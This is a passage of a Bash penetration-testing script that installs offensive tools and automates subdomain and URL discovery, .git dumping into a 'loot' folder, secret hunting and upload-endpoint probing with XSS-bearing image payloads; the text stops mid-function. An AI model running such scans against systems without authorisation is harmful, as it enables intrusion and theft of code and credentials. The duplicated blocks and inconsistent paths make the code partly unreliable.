#!/bin/bash

# =============================================
# AMODA SCANNER - Advanced Web Vulnerability Scanner
# =============================================
# Author: Your Name
# Version: 2.0.0
# Description: Automated security scanning and exploitation tool
# Legal: Only use on systems you have permission to scan
# =============================================

# Strict error handling
set -euo pipefail
IFS=$'\n\t'

# Global configuration
readonly VERSION="2.0.0"
readonly SCAN_DIR="${PWD}/scans"
readonly CONFIG_FILE="${PWD}/config.yaml"
readonly TOOLS_DIR="${PWD}/tools"
readonly WORDLISTS_DIR="${PWD}/wordlists"
readonly PAYLOADS_DIR="${PWD}/payloads"

# Default values
TARGET=""
THREADS=50
PASSIVE_ONLY=false
ACTIVE_SCAN=true
EXPLOIT_CHECKS=true
XSS_CHECKS=true
MAX_RATE=100
AUTO_SAVE=true
TIMESTAMP=$(date +"%Y%m%d_%H%M%S")

# Colors for output
readonly RED='\033[0;31m'
readonly GREEN='\033[0;32m'
readonly YELLOW='\033[1;33m'
readonly BLUE='\033[0;34m'
readonly NC='\033[0m' # No Color

# Default values
TARGET=""
THREADS=50
PASSIVE_ONLY=false
ACTIVE_SCAN=true
EXPLOIT_CHECKS=true
XSS_CHECKS=true
MAX_RATE=100
AUTO_SAVE=true
TIMESTAMP=$(date +"%Y%m%d_%H%M%S")

# Tool paths (already defined as readonly)

# Payload mappings
declare -A PAYLOAD_MAP=(
    [xss]="$PAYLOADS_DIR/xss.txt"
    [sqli]="$PAYLOADS_DIR/SQL.txt $PAYLOADS_DIR/sqli2.txt $PAYLOADS_DIR/blindsqli.txt"
    [lfi]="$PAYLOADS_DIR/lfi.txt $PAYLOADS_DIR/directory_traversal_unix.txt $PAYLOADS_DIR/directory_traversal_win.txt"
    [rce]="$PAYLOADS_DIR/command_injection.txt $PAYLOADS_DIR/allsqli.txt"
    [ssti]="$PAYLOADS_DIR/ssti.txt"
    [ssrf]="$PAYLOADS_DIR/ssrf.txt"
    [xxe]="$PAYLOADS_DIR/xml.txt"
    [redirect]="$PAYLOADS_DIR/redirect.txt"
    [ssti]="$PAYLOADS_DIR/ssti.txt"
    [jwt]="$PAYLOADS_DIR/jwt-secrets.txt"
    [api]="$PAYLOADS_DIR/api.txt"
    [wordpress]="$PAYLOADS_DIR/wordpress-random.txt $PAYLOADS_DIR/wp-content.txt"
    [admin]="$PAYLOADS_DIR/admin.txt $PAYLOADS_DIR/adminer.txt"
    [backup]="$PAYLOADS_DIR/backup_files_only.txt"
    [config]="$PAYLOADS_DIR/config.txt $PAYLOADS_DIR/htaccess $PAYLOADS_DIR/git_config.txt"
)

# Banner
print_banner() {
    clear
    echo -e "${BLUE}"
    echo "    █████╗ ███╗   ███╗ ██████╗ ██████╗  █████╗ "
    echo "   ██╔══██╗████╗ ████║██╔═══██╗██╔══██╗██╔══██╗"
    echo "   ███████║██╔████╔██║██║   ██║██║  ██║███████║"
    echo "   ██╔══██║██║╚██╔╝██║██║   ██║██║  ██║██╔══██║"
    echo "   ██║  ██║██║ ╚═╝ ██║╚██████╔╝██████╔╝██║  ██║"
    echo "   ╚═╝  ╚═╝╚═╝     ╚═╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝"
    echo -e "${NC}"
    echo "   Advanced Multi-Objective Detection & Analysis Scanner"
    echo "   ==================================================="
    echo "   Version: 2.0.0 | Auto-Save: ${GREEN}ENABLED${NC} | Active Scanning: ${GREEN}ENABLED${NC}"
    echo "   Exploit Mode: ${GREEN}ENABLED${NC} | XSS Checks: ${GREEN}ENABLED${NC} | Threads: ${THREADS}"
    echo ""
}

# Print usage information
usage() {
    echo "Usage: $0 -t target.com [options]"
    echo "Options:"
    echo "  -t, --target         Target domain to scan (required)"
    echo "  -o, --output         Output directory (default: ./scans)"
    echo "  -c, --config         Configuration file (default: config.yaml)"
    echo "  -T, --threads        Number of threads (default: 10)"
    echo "  -p, --passive        Passive scanning only (default: false)"
    echo "  -a, --active         Enable active scanning (default: false)"
    echo "  -x, --xss            Enable XSS checks (default: false)"
    echo "  -e, --exploit        Enable exploit checks (default: false)"
    echo "  -r, --rate           Maximum requests per second (default: 10)"
    echo "  -h, --help           Show this help message"
    exit 1
}

# Check if command exists
command_exists() {
    command -v "$1" >/dev/null 2>&1
}

# Check for required dependencies
check_dependencies() {
    echo -e "\n${BLUE}[*]${NC} Checking for required dependencies..."
    
    local missing_deps=0
    
    # List of required commands
    local required_commands=(
        "curl" "wget" "git" "python3" "pip3" "jq" "nmap" "grep" 
        "awk" "sed" "find" "sort" "uniq" "xargs" "tr" "cut"
    )
    
    # Check each required command
    for cmd in "${required_commands[@]}"; do
        if ! command_exists "$cmd"; then
            echo -e "${RED}[!] Missing required dependency: $cmd${NC}"
            ((missing_deps++))
        fi
    done
    
    # Check for Go installation (required for many tools)
    if ! command_exists "go"; then
        echo -e "${YELLOW}[!] Go (golang) is not installed. Some tools may not work.${NC}"
        echo -e "  Install with: sudo apt install golang-go"
    fi
    
    if [ $missing_deps -gt 0 ]; then
        echo -e "\n${RED}[!] $missing_deps required dependencies are missing. Please install them and try again.${NC}"
        exit 1
    fi
    
    echo -e "${GREEN}[+] All required dependencies are installed.${NC}"
}

# Check and install tools if missing
install_tools() {
    echo -e "${BLUE}[*]${NC} Setting up tools directory..."
    mkdir -p "$TOOLS_DIR" "$WORDLISTS_DIR" "$PAYLOADS_DIR"
    
    echo -e "${BLUE}[*]${NC} Checking and installing required tools..."
    
    # List of required tools with installation commands
    declare -A tools=(
        [subfinder]="go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"
        [amass]="go install -v github.com/owasp-amass/amass/v3/...@master"
        [naabu]="go install -v github.com/projectdiscovery/naabu/v2/cmd/naabu@latest"
        [gau]="go install -v github.com/lc/gau/v2/cmd/gau@latest"
        [waybackurls]="go install -v github.com/tomnomnom/waybackurls@latest"
        [ffuf]="go install -v github.com/ffuf/ffuf/v2@latest"
        [nuclei]="go install -v github.com/projectdiscovery/nuclei/v2/cmd/nuclei@latest"
        [dalfox]="go install -v github.com/hahwul/dalfox/v2@latest"
        [httpx]="go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest"
        [gf]="go install -v github.com/tomnomnom/gf@latest"
        [qsreplace]="go install -v github.com/tomnomnom/qsreplace@latest"
        [anew]="go install -v github.com/tomnomnom/anew@latest"
        [gf]="go install -v github.com/tomnomnom/gf@latest"
        [anew]="go install -v github.com/tomnomnom/anew@latest"
        [subjack]="go install -v github.com/haccer/subjack@latest"
        [nuclei]="go install -v github.com/projectdiscovery/nuclei/v2/cmd/nuclei@latest"
        [gospider]="go install -v github.com/jaeles-project/gospider@latest"
        [hakrawler]="go install -v github.com/hakluke/hakrawler@latest"
        [hakcheckurl]="go install -v github.com/hakluke/hakcheckurl@latest"
        [gobuster]="go install -v github.com/OJ/gobuster/v3@latest"
        [subfinder]="go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"
        [katana]="go install -v github.com/projectdiscovery/katana/cmd/katana@latest"
        [unfurl]="go install -v github.com/tomnomnom/unfurl@latest"
        [dnsx]="go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest"
        [puredns]="go install -v github.com/d3mondev/puredns/v2@latest"
        [anew]="go install -v github.com/tomnomnom/anew@latest"
        [gron]="go install -v github.com/tomnomnom/gron@latest"
        [html-tool]="go install -v github.com/tomnomnom/hacks/html-tool@latest"
        [httprobe]="go install -v github.com/tomnomnom/httprobe@latest"
        [meg]="go install -v github.com/tomnomnom/meg@latest"
        [freq]="go install -v github.com/takshal/freq@latest"
        [qsreplace]="go install -v github.com/tomnomnom/qsreplace@latest"
        [interactsh-client]="go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest"
        [notify]="go install -v github.com/projectdiscovery/notify/cmd/notify@latest"
        [mapcidr]="go install -v github.com/projectdiscovery/mapcidr/cmd/mapcidr@latest"
        [tlsx]="go install -v github.com/projectdiscovery/tlsx/cmd/tlsx@latest"
        [chaos-client]="go install -v github.com/projectdiscovery/chaos-client/cmd/chaos@latest"
        [shuffledns]="go install -v github.com/projectdiscovery/shuffledns/cmd/shuffledns@latest"
        [dnsx]="go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest"
        [github-subdomains]="go install -v github.com/gwen001/github-subdomains@latest"
        [gitlab-subdomains]="go install -v github.com/gwen001/gitlab-subdomains@latest"
        [gitdorks_go]="go install -v github.com/damit5/gitdorks_go@latest"
        [gitleaks]="go install -v github.com/gitleaks/gitleaks/v8/cmd/gitleaks@latest"
        [gitrob]="go install -v github.com/michenriksen/gitrob@latest"
        [git-secrets]="go install -v github.com/awslabs/git-secrets@latest"
        [git-all-secrets]="go install -v github.com/anshumanbh/git-all-secrets@latest"
        [trufflehog]="go install -v github.com/trufflesecurity/trufflehog@latest"
        [gitleaks]="go install -v github.com/gitleaks/gitleaks/v8/cmd/gitleaks@latest"
        [gitrob]="go install -v github.com/michenriksen/gitrob@latest"
        [git-secrets]="go install -v github.com/awslabs/git-secrets@latest"
        [git-all-secrets]="go install -v github.com/anshumanbh/git-all-secrets@latest"
        [trufflehog]="go install -v github.com/trufflesecurity/trufflehog@latest"
        [gitleaks]="go install -v github.com/gitleaks/gitleaks/v8/cmd/gitleaks@latest"
        [gitrob]="go install -v github.com/michenriksen/gitrob@latest"
        [git-secrets]="go install -v github.com/awslabs/git-secrets@latest"
        [git-all-secrets]="go install -v github.com/anshumanbh/git-all-secrets@latest"
        [trufflehog]="go install -v github.com/trufflesecurity/trufflehog@latest"
    )

    # Install tools
    for tool in "${!tools[@]}"; do
        if ! command -v "$tool" &>/dev/null; then
            echo -e "${YELLOW}[!] Installing $tool...${NC}"
            eval "${tools[$tool]}"
        else
            echo -e "${GREEN}[+] $tool is already installed${NC}"
        fi
    done
    
    # Install Python tools
    pip3 install -U --user git+https://github.com/sqlmapproject/sqlmap.git
    pip3 install -U --user git+https://github.com/maurosoria/dirsearch.git
    pip3 install -U --user git+https://github.com/s0md3v/Arjun.git
    pip3 install -U --user git+https://github.com/m4ll0m/urlprobe.git
    pip3 install -U --user git+https://github.com/m4ll0m/paramspider.git
    pip3 install -U --user git+https://github.com/m4ll0m/waybackpy.git
    pip3 install -U --user git+https://github.com/m4ll0m/waybackurls.git
    pip3 install -U --user git+https://github.com/m4ll0m/waybackpy.git
    pip3 install -U --user git+https://github.com/m4ll0m/waybackurls.git
    
    # Download wordlists
    echo -e "${BLUE}[*] Downloading wordlists...${NC}"
    wget -q -O "$WORDLISTS_DIR/common.txt" https://gist.githubusercontent.com/jhaddix/86a06c5dc309d08580a018c66354a056/raw/96f4e51d96b2203f19f6381c8c545b278eaa0837/all.txt
    wget -q -O "$WORDLISTS_DIR/subdomains.txt" https://gist.githubusercontent.com/jhaddix/86a06c5dc309d08580a018c66354a056/raw/96f4e51d96b2203f19f6381c8c545b278eaa0837/all.txt
    wget -q -O "$WORDLISTS_DIR/directory-list-2.3-medium.txt" https://raw.githubusercontent.com/daviddias/node-dirbuster/master/lists/directory-list-2.3-medium.txt
    
    echo -e "${GREEN}[+] All tools and wordlists are ready!${NC}"
}

# Create directory structure
setup_directories() {
    echo -e "\n${BLUE}[*]${NC} Setting up directory structure..."
    
    # Create main scan directory with timestamp
    local TIMESTAMPED_SCAN_DIR="$SCAN_DIR/$TARGET/$TIMESTAMP"
    
    # Create all necessary subdirectories
    local DIRS=(
        "$TIMESTAMPED_SCAN_DIR/subdomains"
        "$TIMESTAMPED_SCAN_DIR/urls"
        "$TIMESTAMPED_SCAN_DIR/recon"
        "$TIMESTAMPED_SCAN_DIR/vulnerabilities"
        "$TIMESTAMPED_SCAN_DIR/exploits"
        "$TIMESTAMPED_SCAN_DIR/reports"
        "$TIMESTAMPED_SCAN_DIR/screenshots"
        "$TIMESTAMPED_SCAN_DIR/nmap"
        "$TIMESTAMPED_SCAN_DIR/wordlists"
        "$TIMESTAMPED_SCAN_DIR/payloads"
        "$TIMESTAMPED_SCAN_DIR/loot"
        "$TIMESTAMPED_SCAN_DIR/credentials"
        "$TIMESTAMPED_SCAN_DIR/logs"
    )
    
    for dir in "${DIRS[@]}"; do
        mkdir -p "$dir"
    done
    
    # Create symlinks to common wordlists
    ln -sf "$WORDLISTS_DIR"/* "$TIMESTAMPED_SCAN_DIR/wordlists/" 2>/dev/null || true
    
    # Export the timestamped scan directory for other functions to use
    export TIMESTAMPED_SCAN_DIR
    
    echo -e "${GREEN}[+]${NC} Scan directory: $TIMESTAMPED_SCAN_DIR"
    
    # Save scan metadata
    cat > "$TIMESTAMPED_SCAN_DIR/scan_metadata.json" << EOF
{
    "target": "$TARGET",
    "start_time": "$(date -u +"%Y-%m-%dT%H:%M:%SZ")",
    "scan_id": "$TIMESTAMP",
    "parameters": {
        "active_scan": $ACTIVE_SCAN,
        "exploit_checks": $EXPLOIT_CHECKS,
        "xss_checks": $XSS_CHECKS,
        "threads": $THREADS,
        "max_rate": $MAX_RATE
    }
}
EOF
}

# Passive subdomain enumeration
enumerate_subdomains() {
    echo -e "\n${BLUE}[*]${NC} Starting comprehensive subdomain enumeration..."
    
    # Run multiple passive subdomain enumeration tools in parallel
    echo -e "${BLUE}[*]${NC} Running multiple subdomain enumeration tools..."
    
    # Subfinder with multiple sources
    echo -e "${BLUE}[*]${NC} Running subfinder..."
    subfinder -d "$TARGET" -all -silent -o "$SCAN_DIR/subdomains/subfinder.txt" &
    
    # Amass passive mode
    echo -e "${BLUE}[*]${NC} Running amass (passive mode)..."
    amass enum -passive -d "$TARGET" -o "$SCAN_DIR/subdomains/amass.txt" &
    
    # Findomain for fast subdomain enumeration
    if command -v findomain &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running findomain..."
        findomain -t "$TARGET" -u "$SCAN_DIR/subdomains/findomain.txt" >/dev/null 2>&1 &
    fi
    
    # Assetfinder
    if command -v assetfinder &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running assetfinder..."
        assetfinder --subs-only "$TARGET" > "$SCAN_DIR/subdomains/assetfinder.txt" &
    fi
    
    # Wait for all background processes to complete
    wait
    
    # Combine and deduplicate results
    echo -e "${BLUE}[*]${NC} Consolidating results..."
    cat "$SCAN_DIR/subdomains/"*.txt 2>/dev/null | sort -u > "$SCAN_DIR/subdomains/all_subs.txt"
    
    # Resolve domains to IPs
    echo -e "${BLUE}[*]${NC} Resolving IP addresses..."
    cat "$SCAN_DIR/subdomains/all_subs.txt" | dnsx -silent -a -resp-only -o "$SCAN_DIR/subdomains/ips.txt"
    
    # Get ASN information
    if command -v asnmap &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Getting ASN information..."
        cat "$SCAN_DIR/subdomains/ips.txt" | asnmap -o "$SCAN_DIR/subdomains/asn_info.txt"
    fi
    
    # Get TLS/SSL certificate information
    if command -v tlsx &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Gathering TLS/SSL certificate information..."
        cat "$SCAN_DIR/subdomains/all_subs.txt" | tlsx -silent -json -o "$SCAN_DIR/subdomains/tls_info.json"
    fi
    
    local count=$(wc -l < "$SCAN_DIR/subdomains/all_subs.txt")
    echo -e "${GREEN}[+]${NC} Found $count unique subdomains"
    
    # Save statistics
    echo "{\"subdomains\": $count, \"timestamp\": \"$(date -u +\"%Y-%m-%dT%H:%M:%SZ\")\"}" > "$SCAN_DIR/subdomains/stats.json"
}

# Collect URLs from various sources
collect_urls() {
    echo -e "\n${BLUE}[*]${NC} Collecting URLs from multiple sources..."
    
    local subs_file="$SCAN_DIR/subdomains/all_subs.txt"
    
    # Run multiple URL collection tools in parallel
    echo -e "${BLUE}[*]${NC} Running URL collection tools..."
    
    # GAU (Get All URLs)
    echo -e "${BLUE}[*]${NC} Running gau..."
    cat "$subs_file" | gau --subs --threads $THREADS > "$SCAN_DIR/urls/gau.txt" &
    
    # Wayback URLs
    echo -e "${BLUE}[*]${NC} Running waybackurls..."
    cat "$subs_file" | waybackurls > "$SCAN_DIR/urls/wayback.txt" &
    
    # Katana for crawling
    if command -v katana &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running katana..."
        cat "$subs_file" | katana -d 3 -jc -kf robotstxt,sitemapxml -o "$SCAN_DIR/urls/katana.txt" &
    fi
    
    # GoSpider for deep crawling
    if command -v gospider &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running GoSpider..."
        gospider -S "$subs_file" -o "$SCAN_DIR/urls/gospider" -t $THREADS -d 2 --subs --js --sitemap --robots -w -r >/dev/null 2>&1 &
    fi
    
    # ParamSpider for parameter discovery
    if command -v paramspider &>/dev/null; then
        echo -e "${BLUE}[*]${NC} Running ParamSpider..."
        python3 -m paramspider --domain "$TARGET" --output "$SCAN_DIR/urls/paramspider.txt" >/dev/null 2>&1 &
    fi
    
    wait
    
    # Combine all URLs and deduplicate
    echo -e "${BLUE}[*]${NC} Consolidating URLs..."
    find "$SCAN_DIR/urls/" -type f -name "*.txt" -exec cat {} \; | sort -u > "$SCAN_DIR/urls/all_urls.txt"
    
    # Extract parameters and paths
    echo -e "${BLUE}[*]${NC} Extracting parameters and paths..."
    cat "$SCAN_DIR/urls/all_urls.txt" | unfurl format "%d%q" | sort -u > "$SCAN_DIR/urls/parameters.txt"
    cat "$SCAN_DIR/urls/all_urls.txt" | unfurl paths | sort -u > "$SCAN_DIR/urls/paths.txt"
    
    # Extract JavaScript files
    echo -e "${BLUE}[*]${NC} Extracting JavaScript files..."
    grep -E "\.js(?:\?|$)" "$SCAN_DIR/urls/all_urls.txt" > "$SCAN_DIR/urls/javascript_urls.txt"
    
    # Extract potential API endpoints
    echo -e "${BLUE}[*]${NC} Extracting potential API endpoints..."
    grep -E "(api|graphql|rest|soap|xmlrpc|jsonrpc|rpc)" "$SCAN_DIR/urls/all_urls.txt" > "$SCAN_DIR/urls/api_endpoints.txt"
    
    local count=$(wc -l < "$SCAN_DIR/urls/all_urls.txt")
    echo -e "${GREEN}[+]${NC} Collected $count unique URLs"
    
    # Save statistics
    echo "{\"total_urls\": $count, \"js_files\": $(wc -l < \"$SCAN_DIR/urls/javascript_urls.txt\"), \"api_endpoints\": $(wc -l < \"$SCAN_DIR/urls/api_endpoints.txt\"), \"timestamp\": \"$(date -u +\"%Y-%m-%dT%H:%M:%SZ\")\"}" > "$SCAN_DIR/urls/stats.json"
}

# Run additional security tools
run_additional_tools() {
    echo -e "\n${BLUE}[*]${NC} Running additional security tools..."
    
    # Run WPScan for WordPress sites
    if grep -q -i "wordpress" "$SCAN_DIR/urls/technology.txt"; then
        echo -e "${BLUE}[*]${NC} WordPress detected, running WPScan..."
        docker run --rm wpscanteam/wpscan --url "https://$TARGET" --enumerate vp,vt,tt,cb,dbe,u,m --plugins-detection aggressive -o "$SCAN_DIR/vulnerabilities/wpscan.txt"
    fi
    
    # Run JoomScan for Joomla sites
    if grep -q -i "joomla" "$SCAN_DIR/urls/technology.txt"; then
        echo -e "${BLUE}[*]${NC} Joomla detected, running JoomScan..."
        docker run --rm -v "$SCAN_DIR/vulnerabilities/joomscan:/output" opendns/joomscan -u "https://$TARGET"
    fi
    
    # Run Droopescan for Drupal sites
    if grep -q -i "drupal" "$SCAN_DIR/urls/technology.txt"; then
        echo -e "${BLUE}[*]${NC} Drupal detected, running Droopescan..."
        docker run --rm -v "$SCAN_DIR/vulnerabilities/droopescan:/output" droope/droopescan scan drupal -u "https://$TARGET" -o json > "$SCAN_DIR/vulnerabilities/droopescan.json"
    fi
    
    # Run Nikto for web server scanning
    echo -e "${BLUE}[*]${NC} Running Nikto web server scanner..."
    nikto -h "$TARGET" -output "$SCAN_DIR/vulnerabilities/nikto_scan.html" -Format htm -Tuning x 6
    
    # Run WhatWeb for technology detection
    echo -e "${BLUE}[*]${NC} Running WhatWeb for technology detection..."
    whatweb -v -a 3 "$TARGET" --log-json="$SCAN_DIR/recon/whatweb.json" --log-xml="$SCAN_DIR/recon/whatweb.xml"
    
    # Run WAF detection
    echo -e "${BLUE}[*]${NC} Detecting WAF..."
    wafw00f "$TARGET" -o "$SCAN_DIR/recon/waf_detection.txt"
    
    # Run SSL/TLS testing
    echo -e "${BLUE}[*]${NC} Testing SSL/TLS configuration..."
    testssl.sh -oj "$SCAN_DIR/vulnerabilities/ssl_test.json" "$TARGET"
    
    # Run GitTools for .git exposure
    echo -e "${BLUE}[*]${NC} Checking for exposed .git repositories..."
    python3 /opt/GitTools/Dumper/gitdumper.py "https://$TARGET/.git/" "$SCAN_DIR/loot/git_dump/"
    
    # Run LinkFinder for JavaScript file analysis
    echo -e "${BLUE}[*]${NC} Analyzing JavaScript files for endpoints..."
    while read -r js_file; do
        python3 /opt/LinkFinder/linkfinder.py -i "$js_file" -o cli | tee -a "$SCAN_DIR/urls/js_endpoints.txt"
    done < "$SCAN_DIR/urls/javascript_urls.txt"
    
    # Run SecretFinder for sensitive data in files
    echo -e "${BLUE}[*]${NC} Searching for secrets in files..."
    python3 /opt/SecretFinder/SecretFinder.py -i "$SCAN_DIR/urls/all_urls.txt" -o cli -e -g "$SCAN_DIR/vulnerabilities/secrets.txt"
    
    # Run SubDomainizer for subdomains in JavaScript files
    echo -e "${BLUE}[*]${NC} Finding subdomains in JavaScript files..."
    python3 /opt/SubDomainizer/SubDomainizer.py -l "$SCAN_DIR/urls/javascript_urls.txt" -o "$SCAN_DIR/subdomains/subdomainizer.txt"
    
    # Run GetJS for JavaScript analysis
    echo -e "${BLUE}[*]${NC} Analyzing JavaScript files..."
    getjs --input "$SCAN_DIR/urls/javascript_urls.txt" --output "$SCAN_DIR/recon/js_analysis/"
    
    # Run GetAllUrls for more URL discovery
    echo -e "${BLUE}[*]${NC} Running additional URL discovery..."
    gau -subs "$TARGET" | tee -a "$SCAN_DIR/urls/gau_additional.txt"
    
    # Run ParamSpider for parameter discovery
    echo -e "${BLUE}[*]${NC} Running ParamSpider for parameter discovery..."
    python3 /opt/ParamSpider/paramspider.py -d "$TARGET" --output "$SCAN_DIR/urls/paramspider_results.txt"
    
    # Run GitHound for GitHub secrets scanning
    echo -e "${BLUE}[*]${NC} Running GitHound for GitHub secrets..."
    githound --config-file /opt/gitrob/config.toml --output "$SCAN_DIR/vulnerabilities/githound_results.json" --threads $THREADS
    
    # Run GitRob for GitHub organization scanning
    echo -e "${BLUE}[*]${NC} Running GitRob for organization scanning..."
    gitrob -save "$SCAN_DIR/vulnerabilities/gitrob_results.json" -threads $THREADS -no-expand-orgs "$TARGET"
    
    # Run TruffleHog for Git repository scanning
    echo -e "${BLUE}[*]${NC} Running TruffleHog for Git repository scanning..."
    trufflehog --json --regex --entropy=False "$SCAN_DIR" > "$SCAN_DIR/vulnerabilities/trufflehog_results.json"
    
    # Run Gitleaks for secrets scanning
    echo -e "${BLUE}[*]${NC} Running Gitleaks for secrets scanning..."
    gitleaks detect --source "$SCAN_DIR" --report "$SCAN_DIR/vulnerabilities/gitleaks_results.json"
    
    echo -e "${GREEN}[+]${NC} Additional security tools completed!"
}

# Check if target has upload functionality using multiple techniques
detect_upload_functionality() {
    local target=$1
    local output_file="$SCAN_DIR/upload_detection.txt"
    local nuclei_output="$SCAN_DIR/nuclei_upload_scan.txt"
    local found_uploads=false
    
    echo -e "\n${BLUE}[*]${NC} Starting comprehensive upload functionality detection on $target"
    
    # 1. First, run Nuclei with upload-related templates
    echo -e "\n${BLUE}[*]${NC} Running Nuclei with upload detection templates..."
    nuclei -u "$target" \
        -t "$NUCLEI_TEMPLATES/upload-*.yaml" \
        -o "$nuclei_output" \
        -silent -j -c $THREADS -rate-limit $MAX_RATE
    
    # Check Nuclei results
    if [[ -s "$nuclei_output" ]]; then
        echo -e "${GREEN}[+]${NC} Nuclei found potential upload functionality: {${target}} ${GREEN}[+]${NC}"
        jq -r '"[Nuclei] " + .template + " - " + .info.name + "\n  " + .matched' "$nuclei_output" 2>/dev/null | \
            sort -u | head -10
        grep -o '"matched":"[^"]*' "$nuclei_output" | \
            cut -d'"' -f4 | sort -u >> "$output_file"
        found_uploads=true
    fi
    
    # 2. Check common upload endpoints
    echo -e "\n${BLUE}[*]${NC} Checking common upload endpoints..."
    local upload_endpoints=(
        "/upload" "/admin/upload" "/api/upload" "/file-upload"
        "/upload.php" "/upload.aspx" "/upload.cgi" "/upload.jsp"
        "/admin/upload.php" "/admin/upload.aspx" "/wp-content/plugins/formcraft/file-upload/server/"
        "/filemanager/upload.php" "/assets/plugins/tinymce/plugins/upload/"
    )
    
    for endpoint in "${upload_endpoints[@]}"; do
        local url="${target%/}${endpoint}"
        echo -e "${BLUE}[*]${NC} Checking $url"
        
        # Check if endpoint exists and accepts POST
        if curl -s -I -X OPTIONS "$url" 2>/dev/null | grep -q "allow:.*POST"; then
            echo -e "${GREEN}[+]${NC} Found potential upload endpoint: $url"
            echo "$url" >> "$output_file"
            found_uploads=true
        fi
        
        # Check for common upload forms
        if curl -s "$url" 2>/dev/null | grep -i -q 'type="file"'; then
            echo -e "${GREEN}[+]${NC} Found file upload form at: $url"
            echo "$url" >> "$output_file"
            found_uploads=true
        fi
    done
    
    # 3. Check for common file manager interfaces
    echo -e "\n${BLUE}[*]${NC} Checking for common file managers..."
    local file_managers=(
        "/filemanager/" "/admin/filemanager/" "/assets/filemanager/"
        "/elfinder/" "/kcfinder/" "/tinymce/filemanager/"
        "/responsivefilemanager/" "/admin/responsivefilemanager/"
    )
    
    for manager in "${file_managers[@]}"; do
        local url="${target%/}${manager}"
        if curl -s -o /dev/null -w "%{http_code}" "$url" | grep -q "^2"; then
            echo -e "${GREEN}[+]${NC} Found file manager at: $url"
            echo "$url" >> "$output_file"
            found_uploads=true
        fi
    done
    
    # 4. Check for common CMS upload endpoints
    echo -e "\n${BLUE}[*]${NC} Checking CMS-specific upload endpoints..."
    
    # WordPress
    if curl -s "${target%/}/wp-login.php" | grep -q 'WordPress'; then
        echo -e "${BLUE}[*]${NC} WordPress detected, checking upload endpoints..."
        local wp_endpoints=(
            "/wp-admin/media-new.php" "/wp-admin/async-upload.php"
            "/wp-admin/update.php?action=upload-plugin" "/wp-admin/plugin-install.php"
        )
        
        for endpoint in "${wp_endpoints[@]}"; do
            local url="${target%/}${endpoint}"
            if curl -s -o /dev/null -w "%{http_code}" "$url" | grep -q "^2"; then
                echo -e "${GREEN}[+]${NC} Found WordPress upload endpoint: $url"
                echo "$url" >> "$output_file"
                found_uploads=true
            fi
        done
    fi
    
    # Process results
    if [[ "$found_uploads" = true && -f "$output_file" ]]; then
        echo -e "\n${GREEN}[+]${NC} Found upload functionality at:"
        sort -u "$output_file" | sed 's/^/  /'
        return 0
    else
        echo -e "\n${YELLOW}[-]${NC} No upload functionality detected through automated checks"
        return 1
    fi
}

# Test for image upload vulnerabilities
test_image_upload_vulns() {
    local target=$1
    local output_dir="$SCAN_DIR/image_upload_tests"
    mkdir -p "$output_dir"
    
    # Check if IMG_PAYLOADS_DIR is set and exists
    if [[ -z "$IMG_PAYLOADS_DIR" || ! -d "$IMG_PAYLOADS_DIR" ]]; then
        echo -e "${YELLOW}[!]${NC} Image payloads directory not found: $IMG_PAYLOADS_DIR"
        return 1
    fi
    
    echo -e "\n${BLUE}[*]${NC} Testing for image upload vulnerabilities..."
    echo -e "${YELLOW}[!]${NC} Using payloads from: $IMG_PAYLOADS_DIR"
    
    # First check if target has upload functionality
    if ! detect_upload_functionality "$target"; then
        echo -e "${YELLOW}[!]${NC} Skipping image upload tests - no upload functionality detected"
        return 1
    fi
    
    # Get list of image payloads
    local payloads=("$IMG_PAYLOADS_DIR"/*)
    if [[ ${#payloads[@]} -eq 0 ]]; then
        echo -e "${YELLOW}[!]${NC} No image payloads found in $IMG_PAYLOADS_DIR"
        return 1
    fi
    
    # Test each image payload
    local count=0
    for img in "${payloads[@]}"; do
        if [[ -f "$img" ]]; then
            ((count++))
            local filename=$(basename "$img")
            echo -e "\n${YELLOW}[!]${NC} Testing payload ($count): $filename"
            
            # Extract potential payload from filename
            local payload=""
            if [[ "$filename" == *"onerror="* ]]; then
                payload="$(echo "$filename" | grep -oP 'onerror=\K[^_]*' | head -1 || true)"
            fi
            
            # Upload the image and capture response
            echo -e "${BLUE}[*]${NC} Uploading to: $target/upload"
            curl -s -X POST "$target/upload" \
                 -F "file=@$img" \
                 -o "$output_dir/upload_${count}_${filename//[^a-zA-Z0-9]/_}.response" \
                 -w "\nHTTP_STATUS:%{http_code}\n" | \
                 tee -a "$output_dir/upload_results.txt"
            
            # If we found a payload in the filename, check if it was reflected
            if [[ -n "$payload" ]]; then
                echo -e "${BLUE}[*]${NC} Checking for reflected payload: $payload"
                if grep -q "$payload" "$output_dir/upload_${count}_${filename//[^a-zA-Z0-9]/_}.response"; then
                    echo -e "${RED}[!]${NC} POSSIBLE XSS VULNERABILITY DETECTED! Payload reflected: $payload"
                    echo "VULNERABLE: $filename - Payload reflected: $payload" >> "$output_dir/vulnerable_uploads.txt"
                fi
            fi
            
            echo -e "---" >> "$output_dir/upload_results.txt"
        fi
    done
    
    # Check for successful uploads
    if grep -q "HTTP_STATUS:200" "$output_dir/upload_results.txt" 2>/dev/null; then
        echo -e "\n${GREEN}[+]${NC} Potential successful image uploads found!"
        grep "HTTP_STATUS:200" "$output_dir/upload_results.txt" | \
            sed 's/^/  /' | \
            tee "$output_dir/successful_uploads.txt"
    else
        echo -e "\n${RED}[-]${NC} No successful image uploads detected"
    fi
    
    # Check for potential XSS in filenames
    if [[ -f "$output_dir/vulnerable_uploads.txt" ]]; then
        echo -e "\n${RED}[!]${NC} Potential XSS vulnerabilities found in uploaded filenames:"
        cat "$output_dir/vulnerable_uploads.txt" | sed 's/^/  /'
    fi
}

# Run custom Nuclei templates
run_custom_nuclei_scans() {
    local target=$1
    local output_dir="$SCAN_DIR/nuclei"
    mkdir -p "$output_dir"
    
